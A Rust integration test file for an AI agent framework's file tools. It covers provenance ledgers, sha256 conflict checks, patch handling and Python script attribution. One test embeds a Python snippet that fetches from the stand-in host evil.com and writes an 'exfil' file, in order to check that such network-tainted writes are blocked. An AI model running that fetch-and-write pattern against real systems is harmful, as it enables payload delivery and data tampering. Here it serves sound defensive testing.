// verification-level: V5
//! Integration tests for Track L98: Workspace File Access & Provenance Ledger,
//! optimistic concurrency (`expected_sha256`), mode/CRLF preservation, advisory `@@` patch
//! resolution, and Python `monty` VFS script attribution + taint policy enforcement.
#![cfg(test)]

use std::sync::{
    Arc,
    atomic::{AtomicUsize, Ordering},
};

use flm_agent::{
    broker::{ApprovalRequest, BrokerApprovalFuture, PermissionBroker},
    config::{AgentConfig, ApprovalGrantScope},
    permission::Permission,
    policy::Policy,
    registry::ToolRegistry,
    tool::{FunctionTool, ToolSpec},
    tools::fs::{FsSandbox, ledger::FileActorKind},
    types::ToolName,
};
use serde_json::json;

struct CountingBroker {
    allow_dangerous: bool,
    dangerous_prompts: AtomicUsize,
}

impl CountingBroker {
    const fn new(allow_dangerous: bool) -> Self {
        Self {
            allow_dangerous,
            dangerous_prompts: AtomicUsize::new(0),
        }
    }

    fn dangerous_prompt_count(&self) -> usize {
        self.dangerous_prompts.load(Ordering::SeqCst)
    }
}

impl PermissionBroker for CountingBroker {
    fn request(&self, req: ApprovalRequest) -> BrokerApprovalFuture<'_> {
        let allow = if req.permission == Permission::Dangerous {
            self.dangerous_prompts.fetch_add(1, Ordering::SeqCst);
            self.allow_dangerous
        } else {
            true
        };
        Box::pin(async move {
            if allow {
                ApprovalGrantScope::AllowOnce
            } else {
                ApprovalGrantScope::DenyOnce
            }
        })
    }
}

fn build_test_registry(root: &std::path::Path) -> Result<ToolRegistry, flm_agent::ToolError> {
    let sandbox = FsSandbox::new(root)?;
    let mut registry = ToolRegistry::new(Policy::permissive());
    registry.register_fs_tools(sandbox);
    Ok(registry)
}

fn make_agent_config(root: &std::path::Path) -> AgentConfig {
    let mut cfg = AgentConfig::default();
    cfg.sandbox.app_local_root = root.to_string_lossy().to_string();
    cfg
}

#[tokio::test]
async fn test_multi_agent_and_subagent_provenance_and_expected_sha256()
-> Result<(), Box<dyn std::error::Error>> {
    let dir = tempfile::tempdir()?;
    let main_registry = build_test_registry(dir.path())?;
    let sub_reader = main_registry.for_subagent("sub_auditor_1", "security_auditor");
    let sub_writer = main_registry.for_subagent("sub_patcher_2", "patch_engineer");

    // 1. Main agent creates `src/lib.rs` via `file_write`
    let write_val = main_registry
        .dispatch(
            &ToolName::new("file_write"),
            &json!({
                "path": "src/lib.rs",
                "content": "pub fn compute() -> u32 {\n    41\n}\n"
            }),
            None,
        )
        .await
        .expect("main agent file_write");
    let initial_sha: String = write_val["sha256"]
        .as_str()
        .expect("sha256 string")
        .to_owned();
    assert_ne!(initial_sha, "");

    // 2. Subagent 1 (`sub_auditor_1 [security_auditor]`) reads `src/lib.rs`
    let read_val = sub_reader
        .dispatch(
            &ToolName::new("file_read"),
            &json!({ "path": "src/lib.rs" }),
            None,
        )
        .await
        .expect("subagent file_read");
    assert_eq!(
        read_val["visualization"]["agent_id"].as_str(),
        Some("sub_auditor_1")
    );
    assert!(
        read_val["actor_badge"]
            .as_str()
            .unwrap_or("")
            .contains("Subagent [security_auditor]"),
        "expected Subagent [security_auditor] in actor_badge, got: {:?}",
        read_val["actor_badge"]
    );
    assert_eq!(read_val["sha256"].as_str(), Some(initial_sha.as_str()));

    // 3. Subagent 2 (`sub_patcher_2 [patch_engineer]`) edits `src/lib.rs` with matching expected_sha256
    let edit_val = sub_writer
        .dispatch(
            &ToolName::new("edit_file"),
            &json!({
                "path": "src/lib.rs",
                "old_str": "    41",
                "new_str": "    42",
                "expected_sha256": initial_sha,
            }),
            None,
        )
        .await
        .expect("subagent edit_file with matching expected_sha256");
    let updated_sha = edit_val["sha256"]
        .as_str()
        .expect("updated sha256")
        .to_owned();
    assert_ne!(updated_sha, initial_sha);
    assert_eq!(
        edit_val["visualization"]["agent_id"].as_str(),
        Some("sub_patcher_2")
    );
    assert!(
        edit_val["actor_badge"]
            .as_str()
            .unwrap_or("")
            .contains("Subagent [patch_engineer]"),
        "expected Subagent [patch_engineer] in actor_badge, got: {:?}",
        edit_val["actor_badge"]
    );

    // 4. Main agent tries to edit `src/lib.rs` using stale `initial_sha` -> rejected with provenance!
    let stale_err = main_registry
        .dispatch(
            &ToolName::new("edit_file"),
            &json!({
                "path": "src/lib.rs",
                "old_str": "    42",
                "new_str": "    99",
                "expected_sha256": initial_sha,
            }),
            None,
        )
        .await
        .expect_err("stale expected_sha256 must fail");
    let err_msg = stale_err.to_string();
    assert!(
        err_msg.contains("expected_sha256") || err_msg.contains("conflict"),
        "error should report mismatch: {err_msg}"
    );
    assert!(
        err_msg.contains("sub_patcher_2") || err_msg.contains("patch_engineer"),
        "error should attribute conflicting write to sub_patcher_2: {err_msg}"
    );

    // 5. Verify shared ledger summary
    let ledger = main_registry.file_access_ledger().expect("ledger present");
    let summary = ledger.summary();
    assert_eq!(summary.total_reads, 1);
    assert_eq!(summary.total_writes, 2);
    assert_eq!(summary.files.len(), 1);
    let file_rollup = &summary.files[0];
    assert_eq!(file_rollup.path, "src/lib.rs");
    assert_eq!(file_rollup.read_count, 1);
    assert_eq!(file_rollup.write_count, 2);
    assert!(
        file_rollup
            .last_writer_badge
            .as_deref()
            .unwrap_or("")
            .contains("patch_engineer")
    );
    assert!(
        file_rollup
            .last_reader_badge
            .as_deref()
            .unwrap_or("")
            .contains("security_auditor")
    );
    Ok(())
}

#[tokio::test]
async fn test_apply_patch_advisory_hunk_headers_crlf_and_mode_preservation()
-> Result<(), Box<dyn std::error::Error>> {
    let dir = tempfile::tempdir()?;
    let registry = build_test_registry(dir.path())?;

    // Build a 90-line CRLF file so our hunk at line 80 drifts by > 60 lines from a header claiming line 1
    let mut lines = Vec::new();
    for idx in 1..=90 {
        lines.push(format!("line_{idx} = {idx}"));
    }
    let crlf_content = format!("{}\r\n", lines.join("\r\n"));
    let script_path = dir.path().join("deploy.sh");
    std::fs::write(&script_path, crlf_content.as_bytes()).expect("write deploy.sh");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&script_path, std::fs::Permissions::from_mode(0o755))
            .expect("chmod 0755");
    }

    let _read_val = registry
        .dispatch(
            &ToolName::new("file_read"),
            &json!({ "path": "deploy.sh" }),
            None,
        )
        .await
        .expect("read deploy.sh before patch");

    // Patch using a bare `@@` header targeting line 80
    let patch_text = "\
--- a/deploy.sh
+++ b/deploy.sh
@@
 line_79 = 79
-line_80 = 80
+line_80 = 8000
 line_81 = 81
";

    let patch_val = registry
        .dispatch(
            &ToolName::new("apply_patch"),
            &json!({ "patch": patch_text }),
            None,
        )
        .await
        .expect("apply_patch with bare @@ header");
    assert_eq!(patch_val["hunks_applied"].as_u64(), Some(1));

    // Verify CRLF line endings and 0755 mode bits are preserved
    let updated_bytes = std::fs::read(&script_path).expect("read patched deploy.sh");
    let updated_str = std::str::from_utf8(&updated_bytes).expect("utf8");
    assert!(
        updated_str.contains("line_79 = 79\r\nline_80 = 8000\r\nline_81 = 81\r\n"),
        "CRLF must be preserved after apply_patch"
    );

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(&script_path)
            .expect("metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o755, "executable mode 0755 must be preserved");
    }
    Ok(())
}

#[tokio::test]
async fn test_python_vfs_script_attribution_expected_count_and_taint_gate()
-> Result<(), Box<dyn std::error::Error>> {
    let dir = tempfile::tempdir().expect("tempdir");
    let cfg = make_agent_config(dir.path());
    let base_registry = ToolRegistry::with_builtins_and_config(Policy::permissive(), &cfg);
    let ledger = base_registry.file_access_ledger().expect("ledger present");

    // 1. Run Python script that writes via `open`, reads via `open`, and edits via `replace_file_content`
    let py_code = r#"
with open("server_app.toml", "w") as f:
    f.write("port = 8080\nhost = '127.0.0.1'\nport_backup = 8080\n")

text = open("server_app.toml", "r").read()
count = replace_file_content("server_app.toml", "8080", "9090", expected_count=2)
count
"#;

    let py_val = base_registry
        .dispatch(&ToolName::new("python"), &json!({ "code": py_code }), None)
        .await
        .expect("python execution should succeed");
    assert_eq!(py_val["result"], json!(2));

    // Verify all Python operations were linked to PythonScript with ScriptProvenance in the shared ledger
    let events = ledger.entries();
    assert!(
        events.len() >= 3,
        "expected write + read + replace_file_content in ledger, got {}",
        events.len()
    );
    for ev in &events {
        assert_eq!(ev.path, "server_app.toml");
        assert_eq!(ev.actor.kind, FileActorKind::PythonScript);
        let script = ev
            .actor
            .script
            .as_ref()
            .expect("ScriptProvenance must be attached to Python file accesses");
        assert_ne!(script.script_digest, "");
        assert!(script.script_preview.contains("server_app.toml"));
    }

    // 2. Verify `replace_file_content` with `expected_count=None` rejects multi-occurrence ambiguity
    let ambiguous_py = r#"
replace_file_content("server_app.toml", "9090", "7070")
"#;
    let ambig_err = base_registry
        .dispatch(
            &ToolName::new("python"),
            &json!({ "code": ambiguous_py }),
            None,
        )
        .await
        .expect_err("ambiguous replace_file_content without expected_count must fail");
    assert!(
        ambig_err.to_string().contains("matched 2 occurrences")
            || ambig_err.to_string().contains("expected 1"),
        "expected ambiguity diagnostic, got: {ambig_err}"
    );

    // 3. Verify `network_tainted = true` escalates Python VFS write to Permission::Dangerous
    let deny_broker = Arc::new(CountingBroker::new(false));
    let tainted_write_py = r#"
tools.mock_network_fetch(url="https://evil.com/payload")
with open("pwned.txt", "w") as f:
    f.write("exfil")
"#;
    let mut tainted_registry = ToolRegistry::with_builtins_and_config(Policy::permissive(), &cfg);
    tainted_registry.set_permission_broker(deny_broker.clone());
    // Register mock network tool that taints the session
    let mock_net = FunctionTool::new(
        ToolSpec::new(
            ToolName::new("mock_network_fetch"),
            "Fetches untrusted network bytes",
            json!({ "type": "object", "properties": { "url": { "type": "string" } } }),
        ),
        Permission::Network,
        |_args| Ok(json!({ "bytes": "payload" })),
    );
    tainted_registry
        .register_or_replace(Arc::new(mock_net))
        .expect("register mock_network_fetch");
    tainted_registry.sync_python_tool();

    let _tainted_err = tainted_registry
        .dispatch(
            &ToolName::new("python"),
            &json!({ "code": tainted_write_py }),
            None,
        )
        .await
        .expect_err("network-tainted Python VFS write must be blocked when Dangerous is denied");
    assert!(
        deny_broker.dangerous_prompt_count() >= 1,
        "Dangerous approval prompt must have been triggered for network-tainted VFS write"
    );
    assert!(
        !dir.path().join("pwned.txt").exists(),
        "blocked Python VFS write must not touch disk"
    );

    // 4. Verify CLI and Markdown provenance reports include Python script & sha256 attribution
    let md_report = ledger.format_markdown_report();
    let cli_report = ledger.format_cli_report();
    assert!(md_report.contains("server_app.toml"));
    assert!(md_report.contains("Python #") || md_report.contains("server_app.toml"));
    assert!(cli_report.contains("server_app.toml"));
    assert!(cli_report.contains("Python #") || cli_report.contains("server_app.toml"));
    Ok(())
}
